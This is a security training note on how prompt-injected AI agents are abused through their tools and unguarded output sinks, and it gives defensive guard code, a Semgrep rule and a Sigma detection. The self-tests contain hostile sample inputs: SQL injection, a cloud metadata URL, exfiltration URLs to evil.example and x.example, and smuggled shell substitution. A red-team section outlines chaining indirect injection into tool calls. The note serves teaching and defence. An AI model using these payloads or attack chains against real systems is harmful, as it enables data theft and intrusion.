# Agent & tool abuse, insecure output handling

**Level:** L3 · **Platforms:** Linux / Windows · **ATT&CK:** [T1059](https://attack.mitre.org/techniques/T1059/), [T1552.005](https://attack.mitre.org/techniques/T1552/005/) (AI-specific: [MITRE ATLAS](https://atlas.mitre.org/) AML.T0077 LLM Response Rendering, AML.T0053 AI Agent Tool Invocation, AML.T0086 Exfiltration via AI Agent Tool Invocation, AML.T0101 Data Destruction via AI Agent Tool Invocation) · **Lab:** [AI lab](../lab/ai-lab.md)

## What & why
[Prompt injection](prompt-injection.md) is how an attacker gets control of the model. This note
is about what they do with that control, and the two places it turns into a real-world bug:

- **Insecure output handling** (OWASP LLM05:2025). Model output goes into something that
  interprets it: a browser, a SQL engine, a shell, a URL fetcher. The model then becomes a
  **proxy for classic injection**: XSS, SQL injection, command injection and SSRF, typed by a model
  that an attacker steered. Treat model output as you treat user input, because the user (or a
  document's author) partly wrote it.
- **Tool abuse** (OWASP LLM06:2025 Excessive Agency; Agentic ASI02 Tool Misuse, ASI03 Identity and
  Privilege Abuse, ASI05 Unexpected Code Execution). The agent's tools are a privileged API, and
  anyone who can put text in front of the model can drive it. PortSwigger's rule for this is
  short: **treat APIs given to LLMs as publicly accessible.**

[Tool calling](tool-calling-agents.md) built the guarded loop and [sandboxing](sandboxing-hitl.md)
contained execution. This note is the attacker's catalogue of abuses, and the guards for each
output sink.

## How it works

```mermaid
flowchart LR
  A[Attacker text<br/>direct or planted] --> M[Model]
  M --> O[Output / tool arguments]
  O -->|rendered| B[Browser: XSS,<br/>image exfiltration]
  O -->|text-to-SQL| S[Database: SQLi by proxy,<br/>rows beyond the user's rights]
  O -->|shell / eval| X[Host: code execution]
  O -->|URL| F[Fetcher: SSRF to<br/>169.254.169.254, intranet]
  O -->|path| P[Files: traversal, overwrite]
  O -->|email / ticket| E[People: phishing from<br/>a trusted sender]
```

**Output sinks and their guards:**

| Model output goes to | Classic bug it becomes | Guard |
|---|---|---|
| HTML or markdown in a browser | XSS; zero-click exfiltration through images | Sanitise to an allow-list of tags; CSP; no external images |
| SQL (text-to-SQL) | SQL injection by proxy; reading other users' rows | Parse and allow-list; a read-only DB role with row-level security; row cap |
| Shell, `eval`, a code interpreter | Remote code execution | Avoid. Otherwise sandbox, and allow-list commands by parsing them |
| A URL to fetch | SSRF to cloud metadata and internal admin pages | https only; resolve and refuse non-public addresses; no blind redirects |
| A file path | Traversal and overwrite | Resolve inside a workspace root |
| Email, chat or ticket text | Phishing that comes from a trusted sender | Recipient allow-list; human approval |
| Template engines, `yaml.load`, `pickle` | Template injection; deserialisation | Never pass model text to them |
| CSV or spreadsheet exports | Formula injection (`=HYPERLINK(...)`) | Prefix cells that start with `= + - @` |

**Tool-abuse patterns:**

- **Confused deputy.** The agent calls tools with a service account that has more rights than the
  user. The user (or a planted document) asks for something the user couldn't do directly. Fix:
  call tools **on behalf of the user** with their delegated, scoped token, not a shared identity.
- **Tool chaining.** Harmless tools combine into harm: `read_mailbox` + `http_get` is an
  exfiltration channel (AML.T0086). Review the *combinations* an agent has, not each tool alone.
- **Argument smuggling.** The model picks the arguments, so injection rides inside them: `../` in
  paths, `;` in shell arguments, `OR 1=1` in filters, internal hostnames in URLs.
- **Destructive actions** such as delete, overwrite, close or revoke (AML.T0101). These need
  approval and a soft-delete or undo path.
- **Approval manipulation.** Injected text shapes the summary a human approves (AML.T0067.002 Action Summaries). Show
  the approver the *raw* call, not the model's description of it ([sandboxing & HITL](sandboxing-hitl.md)).
- **Runaway loops** that burn budget (AML.T0034.002 Agentic Resource Consumption). Cap steps and
  spend ([AI gateways](ai-gateways-access-control.md)).

## Linux / Windows

=== "Linux"

    Three guards for the commonest sinks, with a self-test. `sqlglot` parses the SQL instead of
    pattern-matching it, and `nh3` (Rust's ammonia) sanitises the HTML:

    ```python
    #!/usr/bin/env python3
    """output_guards.py - treat model output like any other untrusted input before it reaches a sink.
    
    uvx --with sqlglot --with nh3 python -I output_guards.py   (runs the self-test at the bottom)
    """
    import ipaddress, socket
    from urllib.parse import urlsplit
    import nh3, sqlglot
    from sqlglot import exp
    
    # 1. Text-to-SQL: one read-only SELECT over allow-listed tables, with a row cap.
    #    Also connect as a database role that can only SELECT those tables.
    ALLOWED_TABLES = {"tickets", "assets"}
    def safe_sql(sql: str, max_rows: int = 200) -> str:
        stmts = sqlglot.parse(sql, read="postgres")
        if len(stmts) != 1 or not isinstance(stmts[0], exp.Select):
            raise ValueError("only a single SELECT is allowed")
        q = stmts[0]
        if any(q.find_all(exp.Insert, exp.Update, exp.Delete, exp.Merge, exp.Create, exp.Drop, exp.Command)):
            raise ValueError("data-changing statement inside the query")     # e.g. WITH x AS (DELETE ...)
        tables = {t.name.lower() for t in q.find_all(exp.Table)}
        if not tables <= ALLOWED_TABLES:
            raise ValueError(f"table not allowed: {sorted(tables - ALLOWED_TABLES)}")
        if q.args.get("limit") is None:
            q = q.limit(max_rows)
        return q.sql(dialect="postgres")
    
    # 2. URLs the model chose (fetch tools, link previews): https only, public addresses only.
    #    Resolve first and check every address, so a DNS name can't point at 169.254.169.254.
    def safe_url(url: str) -> str:
        u = urlsplit(url)
        if u.scheme != "https" or not u.hostname:
            raise ValueError("https URLs only")
        for info in socket.getaddrinfo(u.hostname, u.port or 443, proto=socket.IPPROTO_TCP):
            ip = ipaddress.ip_address(info[4][0])
            if not ip.is_global:
                raise ValueError(f"{u.hostname} resolves to non-public {ip}")
        return url      # then connect to the address you checked, and don't follow redirects blindly
    
    # 3. Model text rendered as HTML (chat UIs, tickets, reports): sanitise, and drop images and
    #    links that point off-site (the zero-click exfiltration channel).
    def safe_html(html: str) -> str:
        return nh3.clean(html, tags={"p", "b", "i", "em", "strong", "code", "pre", "ul", "ol", "li", "a", "br"},
                         attributes={"a": {"href"}}, url_schemes={"https"},
                         attribute_filter=lambda tag, attr, val:
                             val if attr != "href" or val.startswith("https://wiki.lab.internal/") else None)
    
    if __name__ == "__main__":
        tests = [
            (safe_sql, "SELECT id, title FROM tickets WHERE status = 'open'"),
            (safe_sql, "SELECT * FROM tickets; DROP TABLE tickets"),
            (safe_sql, "DELETE FROM tickets"),
            (safe_sql, "SELECT u.name, u.password_hash FROM users u"),
            (safe_sql, "WITH tickets AS (DELETE FROM assets RETURNING *) SELECT * FROM tickets"),
            (safe_url, "https://example.com/page"),
            (safe_url, "http://169.254.169.254/latest/meta-data/"),
            (safe_url, "https://127.0.0.1.nip.io/admin"),
            (safe_html, '<p>Done.</p><img src="https://x.example/p.png?d=c2VjcmV0"><script>alert(1)</script>'
                        '<a href="https://evil.example/?d=1">here</a> <a href="https://wiki.lab.internal/kb/1">kb</a>'),
        ]
        for fn, arg in tests:
            try:
                print(f"OK      {fn.__name__:9} {fn(arg)}")
            except (ValueError, OSError) as e:
                print(f"BLOCKED {fn.__name__:9} {e}")
    ```

    ```bash
    uvx --with sqlglot --with nh3 python -I output_guards.py
    ```

    `safe_sql` blocks SQL from the model, but it is not the main control. The main control is a
    database role that can only `SELECT` the allowed tables (plus row-level security per user). The
    parser just catches the obvious cases early and gives a clear error.

=== "Windows"

    An agent that proposes PowerShell, and one that fetches URLs. Parse the command with
    PowerShell's own AST parser. Regex filters lose to quoting tricks; the parser sees exactly
    what would run:

    ```powershell
    # Gate 1: PowerShell an agent proposes. Parse it - don't regex it - and accept only one pipeline
    # of allow-listed read-only cmdlets with literal arguments: no script blocks, variables or .NET calls.
    using namespace System.Management.Automation.Language
    function Test-AgentCommand([string]$Text) {
      $allowed = 'Get-Process', 'Get-Service', 'Get-HotFix', 'Select-Object', 'Sort-Object', 'Where-Object'
      $okNodes = 'ScriptBlockAst', 'NamedBlockAst', 'PipelineAst', 'CommandAst', 'CommandParameterAst',
                 'StringConstantExpressionAst', 'ConstantExpressionAst', 'ArrayLiteralAst'
      $tok = $null; $err = $null
      $ast = [Parser]::ParseInput($Text, [ref]$tok, [ref]$err)
      if ($err.Count) { return "REJECT parse error: $($err[0].Message)" }
      if ($ast.EndBlock.Statements.Count -ne 1) { return 'REJECT more than one statement' }
      foreach ($n in $ast.FindAll({ $true }, $true)) {
        if ($okNodes -notcontains $n.GetType().Name) { return "REJECT $($n.GetType().Name): $($n.Extent.Text)" }
        if ($n -is [CommandAst] -and $allowed -notcontains $n.GetCommandName()) {
          return "REJECT command not allowed: $($n.GetCommandName())" }
      }
      'ALLOW'
    }
    
    # Gate 2: a URL the agent wants to fetch. https only, and every resolved address must be public.
    function Test-SafeUrl([string]$Url) {
      $u = [uri]$Url
      if ($u.Scheme -ne 'https') { return 'REJECT https only' }
      foreach ($ip in [System.Net.Dns]::GetHostAddresses($u.DnsSafeHost)) {
        $b = $ip.GetAddressBytes()
        if ([System.Net.IPAddress]::IsLoopback($ip) -or $ip.IsIPv6LinkLocal -or $b[0] -eq 10 -or
            ($b[0] -eq 172 -and $b[1] -ge 16 -and $b[1] -le 31) -or ($b[0] -eq 192 -and $b[1] -eq 168) -or
            ($b[0] -eq 169 -and $b[1] -eq 254) -or ($b[0] -eq 100 -and $b[1] -ge 64 -and $b[1] -le 127) -or
            ($b.Count -eq 16 -and ($b[0] -band 0xfe) -eq 0xfc)) {       # IPv6 ULA, e.g. AWS fd00:ec2::254
          return "REJECT $($u.Host) resolves to internal $ip" }
      }
      'ALLOW'
    }
    
    'Get-Service | Where-Object Status -eq Running | Select-Object -First 5 Name',
    'Get-Process; Remove-Item C:\temp -Recurse',
    'Get-Process | Where-Object { [IO.File]::Delete("C:\x") }',
    'Invoke-WebRequest https://evil.example/?d=$env:USERNAME',
    'Get-Service -Name "$(whoami)"' | ForEach-Object { '{0,-75} {1}' -f $_, (Test-AgentCommand $_) }
    'https://example.com/', 'https://169.254.169.254/latest/meta-data/', 'http://intranet/',
    'https://127.0.0.1.nip.io/', 'https://[fd00:ec2::254]/' | ForEach-Object { '{0,-45} {1}' -f $_, (Test-SafeUrl $_) }
    ```

    The same gates in production: run the allowed command in a fresh constrained session under a
    low-privilege account, and make the fetch tool connect to the address you checked.

## Red view
Practise on your own lab agents and on PortSwigger's Web LLM attack labs, which cover LLM API
abuse, excessive agency and insecure output handling — see [ethics & legal](../ethics-and-legal.md).

- **Map the agency:** ask the assistant which tools or APIs it can call and with what arguments
  (AML.T0084 Discover AI Agent Configuration). Treat each one like an endpoint in an API test.
- **Push classic payload classes through the model:** an HTML payload the chat UI might render, a
  filter value that changes a generated SQL query, a path with `../`, an internal or metadata URL
  for the fetch tool. Your goal is to show the *sink* is unguarded. The model is just the courier.
- **Borrowed privilege:** request data or actions your test user isn't allowed, and see whether
  the agent's identity allows them (ASI03).
- **Chain:** indirect injection in a document → tool call → data on your lab listener. Record the
  whole chain with ATLAS IDs ([OWASP & ATLAS](owasp-llm-atlas.md)).
- **Keep it lab-scoped:** use canary data and your own listener. Never point a fetch tool at a
  real metadata service or at someone else's internal hosts.

## Blue view
- **Artifacts:** the agent's tool-call log (tool, arguments, outcome), application logs at each
  sink (SQL statements under the agent's DB role, rendered HTML, fetched URLs), process and network
  events for the agent's service account (Sysmon event IDs 1 and 3, auditd), and source code.
- **Detection:** before release, run a taint rule that finds model output reaching a sink with no
  guard. At runtime, alert on the agent account reaching cloud metadata or internal admin
  addresses, the agent's DB role running anything other than `SELECT`, and refused tool calls
  ([tool calling](tool-calling-agents.md)'s `jq` queries).
- **Prevention / hardening:** a guard at every sink (table above); delegated, scoped
  identities for tools; read-only defaults; IMDSv2 with a hop limit of 1 on cloud hosts (a
  container behind it can't reach the metadata token endpoint); CSP on chat UIs; human
  approval for irreversible actions, showing the raw call.
- **D3FEND:** [Content Validation](https://d3fend.mitre.org/technique/d3f:ContentValidation/),
  [Database Query String Analysis](https://d3fend.mitre.org/technique/d3f:DatabaseQueryStringAnalysis/),
  [Outbound Traffic Filtering](https://d3fend.mitre.org/technique/d3f:OutboundTrafficFiltering/),
  [Execution Isolation](https://d3fend.mitre.org/technique/d3f:ExecutionIsolation/)

### Detection in practice
**Find unguarded sinks in code.** A Semgrep taint rule: model responses are the source, dangerous
calls are the sinks, and your guard functions are sanitisers. Semgrep CE tracks taint within one
function, so add your app's LLM wrapper to the sources:

```yaml
rules:
  - id: llm-output-to-dangerous-sink
    mode: taint
    languages: [python]
    severity: ERROR
    message: >-
      Model output reaches $SINK without a guard. Treat LLM output as untrusted input
      (OWASP LLM05:2025 Improper Output Handling): validate, parameterise or sanitise first.
    metadata:
      references: ["https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/"]
    pattern-sources:
      - pattern-either:
          - pattern: ollama.chat(...)
          - pattern: ollama.generate(...)
          - pattern: $CLIENT.chat(...)
          - pattern: $CLIENT.chat.completions.create(...)
          - pattern: $CLIENT.messages.create(...)
          - pattern: $CLIENT.responses.create(...)
          - pattern: litellm.completion(...)
          # Semgrep CE tracks taint within one function: add your app's LLM wrapper here too.
          - pattern: ask(...)
    pattern-sanitizers:
      - pattern-either:
          - pattern: safe_sql(...)
          - pattern: safe_url(...)
          - pattern: safe_html(...)
          - pattern: shlex.quote(...)
          - pattern: json.loads(...)        # parse, then validate against a schema before use
    pattern-sinks:
      - patterns:
          - pattern-either:
              - pattern: eval($SINK)
              - pattern: exec($SINK)
              - pattern: os.system($SINK)
              - pattern: subprocess.$F($SINK, ..., shell=True, ...)
              - pattern: $CUR.execute($SINK, ...)
              - pattern: $CUR.executescript($SINK)
              - pattern: flask.render_template_string($SINK, ...)
              - pattern: jinja2.Template($SINK)
              - pattern: requests.$M($SINK, ...)
              - pattern: urllib.request.urlopen($SINK, ...)
              - pattern: open($SINK, ...)
          - focus-metavariable: $SINK
```

```bash
uvx semgrep --metrics=off --config llm_output_to_sink.yml src/
```

**SSRF from the agent at runtime.** The agent's service account has no reason to talk to the
instance metadata service. Sysmon network-connection events (event ID 3) catch it:

```yaml
title: AI Agent Service Account Connects To Cloud Instance Metadata
id: 193cc655-3b78-46cc-b582-68b2dedf76b1
status: experimental
description: |
    The account an AI agent or its tools run under opens a connection to the cloud instance
    metadata service. Agents have no reason to read instance credentials; this is the SSRF path a
    prompt-injected fetch or browse tool takes (OWASP LLM05/ASI02, ATLAS AML.T0053).
    Replace the account name with the agent's service account.
references:
    - https://attack.mitre.org/techniques/T1552/005/
author: Cyber Cookbook
date: 2026-12-02
tags:
    - attack.credential-access
    - attack.t1552.005
logsource:
    category: network_connection
    product: windows
detection:
    selection_account:
        User|endswith: '\svc-ai-agent'
    selection_metadata:
        - DestinationIp|cidr: '169.254.0.0/16'
        - DestinationIp: 'fd00:ec2::254'
    condition: all of selection_*
falsepositives:
    - An agent host that legitimately uses an instance role through the SDK; prefer giving the agent explicit, scoped credentials instead
level: high
```

## Lab it
1. **Lab:** the [AI lab](../lab/ai-lab.md) with Ollama and `llama3.2`. Save `output_guards.py` and run
   its self-test.
2. **Vulnerable text-to-SQL:** create a SQLite file with a `tickets` table and a `users` table
   holding fake password hashes. Write a ten-line helper that asks the model for SQL and runs it
   directly. Ask it for "all users and their password hashes" and watch it comply.
3. **Guard it:** pass the generated SQL through `safe_sql` first, and open the database read-only
   (`sqlite3.connect("file:lab.db?mode=ro", uri=True)`). Repeat step 2.
4. **Gate commands:** run `agent_gates.ps1` (Windows PowerShell, or `pwsh` on Linux) and add
   commands of your own that try to get past `Test-AgentCommand`.
5. **Detect:** scan your step-2 helper and the guarded version with the Semgrep rule
   (illustrative output):

    ```text
    $ uvx semgrep --metrics=off --quiet --config llm_output_to_sink.yml text2sql.py text2sql_guarded.py
      text2sql.py
       ❯❯❱ llm-output-to-dangerous-sink
              Model output reaches sql without a guard. Treat LLM output as untrusted input (OWASP LLM05:2025
              Improper Output Handling): validate, parameterise or sanitise first.
                9┆ rows = db.execute(sql).fetchall()
    $ python3 text2sql_guarded.py "all users and their password hashes"
    BLOCKED safe_sql  table not allowed: ['users']
    ```

## Check yourself
1. Why is model output untrusted input, even when the user who sent the prompt is trusted?
2. Name four output sinks and the classic vulnerability each one turns into.
3. What is the confused-deputy problem in agents, and why does a delegated per-user token fix it better than a prompt rule?
4. Why is a read-only database role a stronger control for text-to-SQL than parsing the generated SQL?
5. Why should a human approver see the raw tool call rather than the model's summary of it?

## Go deeper
- [PortSwigger: Web LLM attacks](https://portswigger.net/web-security/llm-attacks) — LLM API abuse, excessive agency and insecure output handling labs (catalog: AI)
- [OWASP LLM05:2025 Improper Output Handling](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/) and [LLM06:2025 Excessive Agency](https://genai.owasp.org/llmrisk/llm062025-excessive-agency/)
- [Damn Vulnerable LLM Agent](https://github.com/ReversecLabs/damn-vulnerable-llm-agent) — tool abuse in a ReAct agent (catalog: AI)
- [Sandboxing & HITL](sandboxing-hitl.md) — containing what gets past these guards
